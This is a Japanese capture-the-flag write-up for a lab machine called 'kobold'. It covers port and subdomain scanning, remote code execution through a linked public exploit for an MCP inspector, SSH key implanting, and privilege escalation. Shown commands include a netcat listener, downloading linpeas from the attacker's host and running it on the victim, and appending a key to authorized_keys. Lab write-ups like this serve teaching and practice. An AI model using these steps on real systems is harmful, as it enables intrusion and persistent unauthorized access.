# Machine - kobold
　　
## port scan

ssh, http, ssl, 3552(http)
が開いている


```text
#script無し、全探索
┌──(kali㉿kali)-[~/htb/kobold]         
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt kobold.htb                  
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-24 09:56 -0400
Nmap scan report for kobold.htb (10.129.39.199)
Host is up (0.27s latency).                                                   
Not shown: 65531 closed tcp ports (reset)                             
PORT     STATE SERVICE                                                        
22/tcp   open  ssh                                                            
80/tcp   open  http                                                           
443/tcp  open  https                                                          
3552/tcp open  taserver                                                       
                           nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt xxx.htb  

┌──(kali㉿kali)-[~/htb/kobold]                                                
└─$ nmap -sV -sC -p 22,80,443,3552 --min-rate 500 -oN nmapSelected.txt kobold.htb 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-24 09:59 -0400         
Nmap scan report for kobold.htb (10.129.39.199)                           
Host is up (0.27s latency).                                                   
                                                                              
PORT     STATE SERVICE  VERSION                                               
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:                                                                
|   256 8c:45:12:36:03:61:de:0f:0b:2b:c3:9b:2a:92:59:a1 (ECDSA)           
|_  256 d2:3c:bf:ed:55:4a:52:13:b5:34:d2:fb:8f:e4:93:bd (ED25519)         
80/tcp   open  http     nginx 1.24.0 (Ubuntu)                             
|_http-title: Did not follow redirect to https://kobold.htb/              
|_http-server-header: nginx/1.24.0 (Ubuntu)                               
443/tcp  open  ssl/http nginx 1.24.0 (Ubuntu)                             
|_http-title: 400 The plain HTTP request was sent to HTTPS port           
| tls-alpn:                                                                   
|   http/1.1                                                                  
|   http/1.0                                                                  
|_  http/0.9                                                                  
| ssl-cert: Subject: commonName=kobold.htb                                
| Subject Alternative Name: DNS:kobold.htb, DNS:*.kobold.htb              
| Not valid before: 2026-03-15T15:08:55                                   
|_Not valid after:  2125-02-19T15:08:55
|_http-server-header: nginx/1.24.0 (Ubuntu)            
|_ssl-date: TLS randomness does not represent time
3552/tcp open  http     Golang net/http server                                                                                                              
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
| fingerprint-strings: 
|   GenericLines:             
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest, HTTPOptions: 
|     HTTP/1.0 200 OK
|     Accept-Ranges: bytes
|     Cache-Control: no-cache, no-store, must-revalidate
|     Content-Length: 2081
|     Content-Type: text/html; charset=utf-8
|     Expires: 0
|     Pragma: no-cache
|     Date: Fri, 24 Apr 2026 13:59:58 GMT
|     <!doctype html>
|     <html lang="%lang%">
|     <head>
|     <meta charset="utf-8" />
|     <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
|     <meta http-equiv="Pragma" content="no-cache" />
|     <meta http-equiv="Expires" content="0" />
|     <link rel="icon" href="/api/app-images/favicon" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover" />
|     <link rel="manifest" href="/app.webmanifest" />
|     <meta name="theme-color" content="oklch(1 0 0)" media="(prefers-color-scheme: light)" />
|     <meta name="theme-color" content="oklch(0.141 0.005 285.823)" media="(prefers-color-scheme: dark)" />
|_    <link rel="modu
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.c
gi?new-service :
```
### サブドメイン探索

nmapの結果、サブドメインがありそう。

> DNS:*.kobold.htb  

bin, mcpの2個サブドメインを発見した。/etc/hostsに追加

                                                                                                   ```bash                                             
┌──(kali㉿kali)-[~/htb/kobold]
└─$ ffuf -w /home/kali/SecLists/Discovery/DNS/subdomains-top1million-110000.txt  -u "https://kobold.htb" -H "HOST:FUZZ.kobold.htb" -fc 302

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : https://kobold.htb
 :: Wordlist         : FUZZ: /home/kali/SecLists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.kobold.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 302
________________________________________________

bin                     [Status: 200, Size: 24402, Words: 1218, Lines: 386, Duration: 366ms]
mcp                     [Status: 200, Size: 466, Words: 57, Lines: 15, Duration: 336ms]
```

## Access

### HTTPに繋いでみる。

`http://kobold.htb`にアクセスすると、httpsにリダイレクトされるが特になく。
メールアドレスが記載されてた。

> admin@kobold.htb 

`http://kobold.htb:3552/login`にアクセスすると、arcaneというDocker管理サービスが動いていた。
version1.13.0とのこと。
CVE-2026-23520は1.13.0で治ってるから使えない。

https://bin.kobold.htb/　はPrivateBinというサービスが動いていた。

https://mcp.kobold.htbはMCPJamというサービスが動いていた。

# CVE-2026023744

下記のRCEが刺さった。ユーザフラグGET

```text
//ローカルマシン
$ nc -lnvp 8000
```

https://github.com/suljov/CVE-2026-23744-Remote-Code-Execution-POC/tree/main

ID: ben

```bash
env
SHELL=/bin/bash
PWD=/usr/local/lib/node_modules/@mcpjam/inspector
LOGNAME=ben
HOME=/home/ben
USER=ben
SHLVL=1
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/snap/bin
_=/usr/bin/env

ls -la
total 68
drwxr-xr-x   6 root root  4096 Mar 15 21:23 .
drwxr-xr-x   3 root root  4096 Mar 15 21:23 ..
-rw-r--r--   1 root root   334 Feb 15 10:37 .env.production
-rw-r--r--   1 root root   973 Feb 15 10:37 LICENSE
-rw-r--r--   1 root root  7642 Feb 15 10:37 README.md
drwxr-xr-x   2 root root  4096 Mar 15 21:23 assets
drwxr-xr-x   2 root root  4096 Mar 15 21:23 bin
drwxr-xr-x   5 root root  4096 Mar 15 21:23 dist
drwxr-xr-x 598 root root 20480 Mar 15 21:23 node_modules
-rw-r--r--   1 root root  7154 Feb 15 10:37 package.json

cat .env.production
VITE_CONVEX_URL=https://outstanding-fennec-304.convex.cloud
CONVEX_URL=https://outstanding-fennec-304.convex.cloud
VITE_WORKOS_CLIENT_ID=client_01K4C1TVPBE7JTBFQJF9SDW9P9
VITE_WORKOS_REDIRECT_URI=mcpjam://oauth/callback
CONVEX_HTTP_URL=https://outstanding-fennec-304.convex.site
ENVIRONMENT=production

```

### SSHでアクセスできるようにする

ローカルマシン

```bash
kali $ ssh-keygen -t rsa -b 4096
kali $ cat ~/.ssh/id_rsa.pub
```

ターゲットマシン

```bash
# 1. .sshディレクトリを作成
mkdir -p ~/.ssh

# 2. 公開鍵をauthorized_keysに書き込む
# (以下の "ssh-rsa ..." の部分を、先ほどコピーした自分の鍵に書き換えて実行)
echo "ssh-rsa AAAAB3Nza...[あなたの公開鍵]..." >> ~/.ssh/authorized_keys

# 3. パーミッションを適切に設定（これを行わないとSSHが拒否されます）
chmod 700 ~/.ssh
chmod 600 ~/.ssh/authorized_keys
```

```bash
kali $ ssh ben@kobold.htb
```

## 管理者権限を取得

### LinPEAS

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

victim$ wget http://10.10.14.3:8000/linpeas.sh
victim$ chmod +x linpeas.sh
./linpeas.sh -a > linpeas.txt
less -r linpeas.txt
```

気になるところを抜粋する。

6274, 43181, 8080が開いている。


3台他にもマシンがあるみたい
10.129.41.10　Nathanのsecurity dashboard
10.129.41.11  IIS windows server
10.129.41.12  IIS windows server

```
╔══════════╣ Active Ports
╚ https://book.hacktricks.xyz/linux-unix/privilege-escalation#open-ports
tcp        0      0 0.0.0.0:443             0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:6274          0.0.0.0:*               LISTEN      1639/node           
tcp        0      0 127.0.0.1:43181         0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.54:53           0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
tcp6       0      0 :::3552                 :::*                    LISTEN      -  

╔══════════╣ Scanning local networks (using /24)
══╣ Discovering hosts in 10.129.41.61/24
Scanning top ports of 10.129.41.10
Connection to 10.129.41.10 21 port [tcp/*] succeeded!
Connection to 10.129.41.10 22 port [tcp/*] succeeded!
Connection to 10.129.41.10 80 port [tcp/*] succeeded!

Scanning top ports of 10.129.41.11
Connection to 10.129.41.11 135 port [tcp/*] succeeded!
Connection to 10.129.41.11 139 port [tcp/*] succeeded!
Connection to 10.129.41.11 3268 port [tcp/*] succeeded!
Connection to 10.129.41.11 3269 port [tcp/*] succeeded!
Connection to 10.129.41.11 389 port [tcp/*] succeeded!
Connection to 10.129.41.11 445 port [tcp/*] succeeded!
Connection to 10.129.41.11 464 port [tcp/*] succeeded!
Connection to 10.129.41.11 53 port [tcp/*] succeeded!
Connection to 10.129.41.11 593 port [tcp/*] succeeded!
Connection to 10.129.41.11 636 port [tcp/*] succeeded!
Connection to 10.129.41.11 80 port [tcp/*] succeeded!
Connection to 10.129.41.11 88 port [tcp/*] succeeded!

Scanning top ports of 10.129.41.12
Connection to 10.129.41.12 135 port [tcp/*] succeeded!
Connection to 10.129.41.12 139 port [tcp/*] succeeded!
Connection to 10.129.41.12 3268 port [tcp/*] succeeded!
Connection to 10.129.41.12 3269 port [tcp/*] succeeded!
Connection to 10.129.41.12 389 port [tcp/*] succeeded!
Connection to 10.129.41.12 445 port [tcp/*] succeeded!
Connection to 10.129.41.12 464 port [tcp/*] succeeded!
Connection to 10.129.41.12 53 port [tcp/*] succeeded!
Connection to 10.129.41.12 593 port [tcp/*] succeeded!
Connection to 10.129.41.12 636 port [tcp/*] succeeded!
Connection to 10.129.41.12 80 port [tcp/*] succeeded!
Connection to 10.129.41.12 88 port [tcp/*] succeeded!

```

[CVE-2026-31431](https://github.com/AliHzSec/CVE-2026-31431) がニュースになっていたので使ってみると簡単にrootが取れた。
